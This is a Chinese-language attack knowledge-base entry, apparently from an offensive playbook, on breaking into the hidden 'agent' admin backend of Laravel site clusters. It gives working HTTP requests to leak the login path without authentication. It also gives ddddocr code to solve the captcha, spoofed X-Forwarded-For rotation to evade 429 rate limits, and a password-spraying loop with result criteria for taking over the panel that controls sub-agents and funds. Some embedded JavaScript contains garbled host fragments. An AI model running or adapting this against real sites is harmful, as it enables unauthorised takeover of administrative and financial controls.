# 第二套后台（代理后台）隐藏入口暴露 + captcha 可 OCR + 429 可伪造 XFF 轮换旁路

> 与主后台条目（kb#780：`/admin/door-<随机>/login`，须代理池轮换真实出口 IP）的区别：
> 本入口 1) 不做 door 随机化，直接以 `/index.php` 前缀 + JS 明文跳转下发；2) 频控按 `X-Forwarded-For` 计键，可用伪造私网 XFF 轮换旁路，无需换真实出口 IP。

## 前置条件
- 目标为自研 Laravel 站群（同一套后台常有「主后台 /admin」+「代理后台 /index.php/agent」两套登录面）。
- 目标可达；工作机具备 `ddddocr`（`pip install ddddocr`），无需任何凭据。
- 确认存在代理后台入口：主后台壳路由或常见 `/index.php/agent/index` 可试（Laravel 站点 `index.php` 前缀路由常见于 think/laravel 混合部署）。

## 复现步骤

### 1) 未认证取代理后台壳路由 → 回显登录门路径
```
GET /index.php/agent/index HTTP/2
Host: <TARGET>
User-Agent: <浏览器 UA>
```
判据（200 即命中）：
```html
<script>target186.example.com.alert("登录超时，请重新登录");target186.example.com.location.href="https://<TARGET>/index.php/agent/login";</script>
```
说明：服务端不返 302/401，而是 200 + JS 明文跳转，把隐藏的代理后台登录路径直接交给匿名用户。

### 2) 取登录页、_token 与 captcha 图地址
```
GET /index.php/agent/login HTTP/2
Host: <TARGET>
```
页面含：
- 表单 `action=.../index.php/agent/login`
- 字段：`_token` / `name` / `password` / `captcha`
- 验证码图：`src=.../index.php/captcha/flat?<cid>`

用同一 Cookie jar 保存会话（captcha 与 session 绑定）。

### 3) OCR 识别验证码（与主后台同一 mews/captcha flat 组件）
```python
import ddddocr
ocr = ddddocr.DdddOcr(show_ad=False)
cap = ocr.classification(open('cap.png','rb').read) # e.g. '9284'
```

### 4) POST 验证口令（带伪造 XFF 绕过 429）
```
POST /index.php/agent/login HTTP/2
Host: <TARGET>
X-Forwarded-For: 10.<a>.<b>.<c> # 每轮换一个私网值，按 XFF 计键时不累计
Content-Type: application/x-www-form-urlencoded

_token=<csrf>&name=admin&password=XXXXXXXX&captcha=9284
```
判据：
| 现象 | 含义 |
|-|-|
| `422 {"status":"error","code":422,"message":"用户名或密码错误"}` | captcha 已过、口令错 → 继续喷洒 |
| 「验证码错误」 | OCR 错，重取图重试 |
| `429`「请勿频进行繁点击操作」 | 当前计数达阈值；换一个伪造 XFF 私网值（10.x/172.16-31.x/192.168.x）重试 |
| 非以上错误 | 口令命中，进后台 |

### 5) 组合喷洒闭环
```
for password in dict:
 GET /index.php/agent/login # 刷新 _token + captcha（同一 jar）
 cap = ddddocr.classification(img)
 POST /index.php/agent/login (_token, name, password, captcha=cap)
 Header: X-Forwarded-For: 10.<rand a>.<rand b>.<rand c>
 if resp 非 422 且非「验证码错误」且非 429 -> HIT
```
实测约 100 组常见口令未命中（属被墙，非原理不通）；命中即接管代理后台，代理后台可管理下级代理/额度/资金配置。

## 失败常见原因
- 一直「验证码错误」：图未按会话取（captcha 绑 session，必须同一 Cookie jar）；或图端点漏带 Cookie。
- 一直 419/CSRF：`_token` 过期，每轮 GET 刷新并按同一 jar 提交。
- 一直 429 且换 XFF 无效：个别部署按真实 TCP 源 IP 计键（此时改用 kb#780 的代理池轮换真出口 IP 法）。
- `/index.php/agent/index` 直接 404：该站未开代理后台，或前缀不同（可试 `/agent/index`、`/admin/agent/index`，或从主后台前端 JS 里 grep 「agent/login」）。

## 价值
- 代理后台是主后台之外的第二套管理面，常被判「隐藏」而疏于防护；其登录门路径可被未认证回显 → 防御仅剩 captcha + 频控两层，而两层均易自动化绕过，代理后台管理口令可被无限脚本化尝试。
- 与主后台攻击面并行：主后台被墙时，代理后台可能是更松的口子。
